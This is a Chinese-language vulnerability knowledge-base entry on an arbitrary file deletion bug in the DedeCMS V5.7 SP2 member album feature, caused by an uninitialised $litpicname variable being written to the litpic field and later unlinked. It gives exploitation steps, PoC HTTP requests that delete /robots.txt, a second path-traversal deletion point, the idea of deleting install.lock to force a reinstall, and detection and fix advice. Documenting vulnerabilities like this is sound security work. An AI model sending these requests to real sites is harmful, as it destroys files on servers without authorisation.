---
id: web-php-dedecms-v57-sp2-album-add-litpicname-var-overwrite-unlink
title: 'DedeCMS V5.7 SP2 会员中心新建图集 album_add.php：未初始化变量 $litpicname 变量覆盖 $litpic 写入 #@__archives.litpic，删除图集触发 dopost=delArc → DelArc → inc_batchup.php @unlink(DEDEROOT.litpic) 任意文件删除（如 /robots.txt）'
type: scenario
domain: web
path: web/php
technique: dedecms-album-add-litpicname-var-overwrite-unlink-arbitrary-delete
tags:
- web
- php
- dedecms
- arbitrary-file-delete
- variable-overwrite
- unlink
- member
- front-end
- cms
- litpic
cve: []
severity: high
confidence: medium
affected_versions: DedeCMS V5.7 SP2（原文标题标记）
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1482
  verified_at: '2026-12-21T17:14:23+08:00'
  notes: '已对照原文核对：album_add.php include archives_check.php 后在 $formhtml==1 分支用未初始化的 $litpicname 执行 $litpic=$litpicname 覆盖原初始化值并 INSERT 入 #@__archives.litpic；archives_do.php dopost=delArc 按 issystem!=-1（默认 1）调 DelArc；inc_batchup.php 以 DEDEROOT 拼接 litpic 后 @unlink（原文示例 /robots.txt），各代码段与原文逐段一致；原文未给完整请求报文，PoC 已注明为按文中点名变量给出的最小示意；「其它任意文件删除点」archives_do.php 的正则前缀匹配与 unlink 描述与原文一致；affected_versions「DedeCMS V5.7 SP2（原文标题标记）」来自原文标题，原文未给具体补丁版本；dedup 复核 top 候选为其它 DedeCMS 文件删除/上传卡，非同链；domain 与 path 首段一致、cve 为 []、无 sources 字段、无赛事名/站点名。未验证点：未搭建 DedeCMS 环境复现利用（原文 6 张验证截图为外链图床未随文保存）。'
url: /docs/web/php/web-php-dedecms-v57-sp2-album-add-litpicname-var-overwrite-unlink/
draft: false
kb_aliases:
- DedeCMS 前台任意文件删除
- DedeCMS V5.7 SP2 任意文件删除
- 织梦 会员 图片集 任意文件删除
- album_add.php litpicname 变量覆盖
- litpic 任意文件删除 delArc
- inc_batchup.php unlink litpic
---

## 一句话结论

DedeCMS V5.7 SP2 会员中心「新建图片集」接口 `/member/album_add.php` 在 include `archives_check.php`（其末尾已用 MemberUploads 初始化 `$litpic`）之后，又执行 `$litpic = $litpicname;`：`$litpicname` 与 `$formhtml` 都未初始化、可用变量覆盖控制，满足 `$formhtml==1`、`$litpic==''`、`!empty($litpicname)` 时把任意路径写入 `#@__archives.litpic`；随后删除该图片集触发 `archives_do.php` 的 `dopost=delArc` → `DelArc()` → `/member/inc/inc_batchup.php` 用 `DEDEROOT.$litpic` 拼接后 `@unlink`，即可删除程序根目录下任意文件（原文示例 `/robots.txt`）。

## 原理

- **正常初始化**：`archives_check.php`（被 `album_add.php` 文件头 include）末尾初始化缩略图：`$litpic = MemberUploads('litpic', '', $cfg_ml->M_ID, 'image', '', $cfg_ddimg_width, $cfg_ddimg_height, FALSE);`，因此在其它功能模块里不能从外部控制 `$litpic`。
- **覆盖点**：`album_add.php` 在 include 之后有一段（`$formhtml` 先经 `GetCurContentAlbum` 分支）：
  ```php
  if($formhtml==1)
  {
      $imagebody = stripslashes($imagebody);
      $imgurls .= GetCurContentAlbum($imagebody,$copysource,$litpicname);
      if($ddisfirst==1 && $litpic=='' && !empty($litpicname))
      {
          $litpic = $litpicname;
          $hasone = true;
      }
  }
  ```
  `$formhtml`、`$litpicname` 均未初始化（原文称可利用变量覆盖直接控制）；只要 `formhtml=1`、`litpic` 为空、`litpicname` 非空，就会执行 `$litpic = $litpicname`，覆盖 `archives_check.php` 刚初始化好的 `$litpic`。
- **入库**：随后 `INSERT INTO #@__archives(... litpic ...) VALUES (... '$litpic' ...)` 把攻击者给的路径持久化到该文章的 `litpic` 列。
- **删除触发**：`/member/archives_do.php` 的 `dopost=="delArc"` 分支按 `$row['issystem']!=-1`（默认 1）调用 `DelArc($aid)`；`/member/inc/inc_batchup.php` 中：
  ```php
  $licp = $dsql->GetOne("SELECT litpic FROM `#@__archives` WHERE id = '$aid'");
  if($licp['litpic'] != "")
  {
      $litpic = DEDEROOT.$licp['litpic'];
      if(file_exists($litpic) && !is_dir($litpic))
      {
          @unlink($litpic);
      }
  }
  ```
  `DEDEROOT` 是程序根目录到织梦根目录的绝对路径常量，所以 `litpic` 只需填相对程序根目录的路径（如 `/robots.txt`），不需要 `../` 跨目录。
- **成立条件**：文件 `file_exists` 且 `!is_dir` 才会 `@unlink`；任意文件删除可用于删 `install.lock` 触发重装、删配置/入口文件等。

## 触发条件

- 目标为 DedeCMS V5.7 SP2（原文标题标记），前台开放会员注册/登录且会员中心启用图集（图片集）功能。
- 攻击者持有一个普通前台会员账号。
- `$formhtml` / `$litpicname` 可被请求覆盖（原文称变量覆盖，未展开具体参数注入点）。
- 目标文件在程序根目录（DEDEROOT）下、存在且非目录。

## 利用步骤

1. 注册/登录前台会员，进入会员中心 → 图片集 → 新建图片集。
2. 抓包提交新建图片集请求（`POST /member/album_add.php`），除正常图集字段外，附加/覆盖 `formhtml=1` 与 `litpicname=<目标文件相对程序根目录的路径>`（如 `/robots.txt`），`litpic` 留空（不传缩略图）。
3. 提交成功后查数据库 `#@__archives` 新建记录的 `litpic` 字段，应为 `/robots.txt`（原文用数据库截图确认成功插入）。
4. 在会员中心删除刚新建的图片集（`POST /member/archives_do.php`，`dopost=delArc&aid=<新图集id>`）。
5. 触发 `DelArc()` → `/member/inc/inc_batchup.php` 的 `@unlink(DEDEROOT.'/robots.txt')`，目标文件被删除（原文验证「文件成功删除」）。

## PoC

```http
# 第 1 步：会员登录后新建图片集，附加覆盖 litpicname / formhtml（示意；具体表单字段按站点版本）
POST /member/album_add.php HTTP/1.1
Host: <target>
Cookie: <会员登录 Cookie>
Content-Type: application/x-www-form-urlencoded

formhtml=1&litpicname=/robots.txt&litpic=&typeid=<图集栏目>&title=<标题>&...（图集其它必填字段）
```

```http
# 第 2 步：删除该图片集，触发 DelArc → inc_batchup.php 的 unlink
POST /member/archives_do.php HTTP/1.1
Host: <target>
Cookie: <会员登录 Cookie>
Content-Type: application/x-www-form-urlencoded

dopost=delArc&aid=<新图集id>
```

关键代码（原文摘录）：

```php
// /member/album_add.php（include archives_check.php 之后）
if($formhtml==1)
{
    $imagebody = stripslashes($imagebody);
    $imgurls .= GetCurContentAlbum($imagebody,$copysource,$litpicname);
    if($ddisfirst==1 && $litpic=='' && !empty($litpicname))
    {
        $litpic = $litpicname;   // 覆盖 archives_check.php 初始化的 $litpic
        $hasone = true;
    }
}

// /member/inc/inc_batchup.php（DelArc 内部）
$licp = $dsql->GetOne("SELECT litpic FROM `#@__archives` WHERE id = '$aid'");
if($licp['litpic'] != "")
{
    $litpic = DEDEROOT.$licp['litpic'];
    if(file_exists($litpic) && !is_dir($litpic)) { @unlink($litpic); }
}
```

说明：原文未给出完整请求报文（验证截图是 6 张外链图床图片，未随文保存），POST 参数是按文中点名的 `formhtml`、`litpicname` 变量给出的最小示意。

## 变体与关联

- 第二处删除点（原文「其它任意文件删除点」）：`/member/archives_do.php` 删除缩略图分支 `if(trim($row['litpic'])!='' && preg_match("#^".$cfg_user_dir."/{$cfg_ml->M_ID}#", $row['litpic'])) { ... @unlink($cfg_basedir.$row['litpic']); }`——正则只锚定前缀 `$cfg_user_dir/$M_ID`，`$row['litpic']` 带 `../` 即可跨目录拼 `$cfg_basedir` 删除任意文件；原文仅点到为止，未给出该处完整触发细节。
- 同类「未初始化变量/变量覆盖 → unlink」：[[web-php-var-overwrite-files-tmpname-unlink-arbitrary-delete]]、[[web-php-dcr-cms-variable-register-unlink-dir-arbitrary-delete]]。
- 同 CMS 其它任意文件删除：[[web-php-dedecms-cve-2022-30508-upload-delete-path-traversal]]（upload.php delete 参数）、[[web-php-dedecms-v6-file-manage-delete-path-traversal]]（V6 后台）、[[web-php-dedecms-update-guide-files-array-copy-unlink]]（后台 update_guide）。
- 其它 CMS 的 litpic 删除：[[web-php-bluecms-user-face-pic3-lit-pic-arbitrary-file-delete]]。

## 检测与防御

- 检测：会员新建图集后 `#@__archives.litpic` 出现非上传目录路径（如 `/robots.txt`、`../`）应告警；关注会员「新建图集→立即删除」且 litpic 非正常上传路径的短时行为。
- 修复：`album_add.php` 不要在 include 之后用未初始化变量覆盖 `$litpic`（对 `$litpicname` 做白名单/规范化校验，或删掉该赋值分支）；`DelArc`/`inc_batchup.php` 删除前用 `realpath` 校验目标必须位于 `uploads` 目录内；升级到已修复版本。
- 通用：删除文件前做路径归一化与前缀校验；不用的会员图集功能可关闭。
